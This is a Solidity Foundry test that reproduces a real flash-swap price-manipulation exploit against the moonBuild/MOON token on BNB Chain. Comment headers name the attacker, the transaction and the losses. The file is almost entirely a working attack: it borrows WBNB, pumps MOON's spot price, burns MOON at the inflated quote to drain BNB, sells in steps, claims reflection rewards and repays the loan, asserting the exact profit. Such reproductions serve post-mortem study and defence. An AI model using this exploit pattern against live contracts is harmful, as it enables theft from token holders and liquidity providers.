// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~24.2 BNB left the MOON token (24.64 -> 0.45 BNB); the attacker kept ~0.69 WBNB
// Attacker : https://bscscan.com/address/0x7ee6611fb2faa6f177b5264d5924945c0c393686
// Attack Contract : https://bscscan.com/address/0x235a42715c5f835927d9308cc3a8c615dab23ee7
// Vulnerable Contract : https://bscscan.com/address/0xfaf765ac609e4f3f85923ebae571e7f6ef3569f3
// Attack Tx : https://bscscan.com/tx/0xa725f098d146ec12487662efa01dae66f6279494144b18b52643aa90ad8658a2

// @Info
// Vulnerable Contract Code (moonBuild) : https://bscscan.com/address/0xfaf765ac609e4f3f85923ebae571e7f6ef3569f3#code
// MOON token (pays the BNB) : https://bscscan.com/address/0xb964ce057373249f1d486e4fc17ef619dac7a888#code

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133222919174316187
// moonBuild.burnToHolder(amount, inviter) burns the caller's MOON and values it with the PancakeSwap router's quote
// getAmountsOut(amount, [MOON, WBNB]), which is the pair's spot price, then makes the MOON token send that much BNB to
// moonBuild. The caller is credited deserved / 1e9 moonBuild tokens, and every moonBuild holder earns reflections that
// receiveRewards pays out in BNB. The spot price can be moved inside one transaction. The attacker flash-swaps 54.49 WBNB
// from a Nomiswap pair, buys 1,151,700 MOON (about 83% of the MOON/WBNB pair), calls burnToHolder with an amount quoted at
// that pushed price, so the MOON token pays out far more BNB than the MOON is worth after the buy, sells the MOON back to
// the pair in steps of 10,500, burns a second time when the MOON token has refilled with BNB from its fee sales, claims
// the reflection with receiveRewards (10.339 BNB), wraps it, and repays the flash swap. The transaction was sent from an
// EOA (0x7ee6...3686) to the attack contract; here the test contract plays the attack contract, which held 0.01 WBNB of
// the attacker's own before the transaction. The profit equals the attack contract's net WBNB change to the wei (its BNB
// balance was 0 before and after).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface IWBNB is IERC20 {
    function deposit() external payable;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function sync() external;
}

interface IMoonBuild {
    function setInvitation(address inviter) external;
    function burnToHolder(uint256 amount, address inviter) external;
    function receiveRewards(address to) external;
}

contract MOON_exp is BaseTestWithBalanceLog {
    IWBNB constant WBNB = IWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant MOON = IERC20(0xb964CE057373249f1d486E4fC17Ef619dAC7A888);
    IPair constant NOMI_PAIR = IPair(0xe2Bbf54Dc0ccDD0Cf6270f2aF2f62FF79903Bb27); // USDT/WBNB on Nomiswap, token1 = WBNB
    IPair constant MOON_PAIR = IPair(0x1fF11685Be06A928022b053CeBAb01EE07482751); // token0 = MOON, token1 = WBNB
    IMoonBuild constant MOON_BUILD = IMoonBuild(0xfaF765aC609E4f3F85923EBAE571E7f6Ef3569F3);
    address constant ATTACKER_EOA = 0x7EE6611FB2faA6F177b5264D5924945c0c393686;

    uint256 constant OWN_WBNB = 0.01 ether; // WBNB the attack contract already held
    uint256 constant FLASH = 54_490_391_752_782_629_540;
    uint256 constant MOON_BOUGHT = 1_151_700_000_000_000_000_000_000;
    uint256 constant FIRST_BURN = 270_658_255_199_589_349_519_647;
    uint256 constant SECOND_BURN = 5_595_355_775_449_773_965_191;
    uint256 constant REPAY = 54_544_992_144_535_412_169;

    function setUp() public {
        vm.createSelectFork("bsc", 37_337_809 - 1);
        fundingToken = address(WBNB);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(MOON), "MOON");
        vm.label(address(NOMI_PAIR), "Nomiswap USDT/WBNB pair");
        vm.label(address(MOON_PAIR), "MOON/WBNB pair");
        vm.label(address(MOON_BUILD), "moonBuild");

        // The attack contract already held 0.01 WBNB of the attacker's own; the test contract wraps 0.01 BNB of its own
        // balance (foundry's default test-contract balance) to start from the same WBNB. The profit is measured from it.
        WBNB.deposit{value: OWN_WBNB}();
    }

    receive() external payable {}

    function testExploit() public balanceLog {
        uint256 wbnbBefore = WBNB.balanceOf(address(this));

        NOMI_PAIR.sync();
        MOON_PAIR.sync();
        NOMI_PAIR.swap(0, FLASH, address(this), "0x0");

        uint256 profit = WBNB.balanceOf(address(this)) - wbnbBefore;
        emit log_named_decimal_uint("attacker WBNB profit", profit, 18);
        assertEq(profit, 694_110_835_463_615_047);
    }

    function nomiswapCall(address, uint256, uint256, bytes calldata) external {
        // 1. Buy MOON with the flash-swapped WBNB plus the 0.01 WBNB the contract held: the MOON price goes up.
        MOON_BUILD.setInvitation(ATTACKER_EOA);
        WBNB.transfer(address(MOON_PAIR), FLASH + OWN_WBNB);
        MOON_PAIR.swap(MOON_BOUGHT, 0, address(this), "");
        MOON.transfer(address(MOON_PAIR), 1); // makes the MOON token sell its fee MOON at the pushed price

        // 2. Burn MOON for BNB valued at the pushed spot price, then sell 10,500 MOON at a time. The MOON token's
        // own sales refill its BNB, and a second burn takes that too.
        MOON_BUILD.burnToHolder(FIRST_BURN, address(this));
        sell(10_500 ether - 1);
        for (uint256 i = 0; i < 15; i++) sell(10_500 ether);
        MOON_BUILD.burnToHolder(SECOND_BURN, address(this));
        for (uint256 i = 0; i < 65; i++) sell(10_500 ether);
        sell(MOON.balanceOf(address(this)));

        // 3. Claim the reflection in BNB, wrap it and repay the flash swap.
        uint256 bnbBefore = address(this).balance;
        MOON_BUILD.receiveRewards(address(this));
        WBNB.deposit{value: address(this).balance - bnbBefore}();
        WBNB.transfer(address(NOMI_PAIR), REPAY);
    }

    // Transfer MOON into the pair and take WBNB out, pricing the sale with the pair's 0.25% fee.
    function sell(uint256 amount) internal {
        MOON.transfer(address(MOON_PAIR), amount);
        (uint256 rMoon, uint256 rWbnb,) = MOON_PAIR.getReserves();
        uint256 amountIn = MOON.balanceOf(address(MOON_PAIR)) - rMoon;
        MOON_PAIR.swap(0, amountIn * 9975 * rWbnb / (rMoon * 10_000 + amountIn * 9975), address(this), "");
    }
}
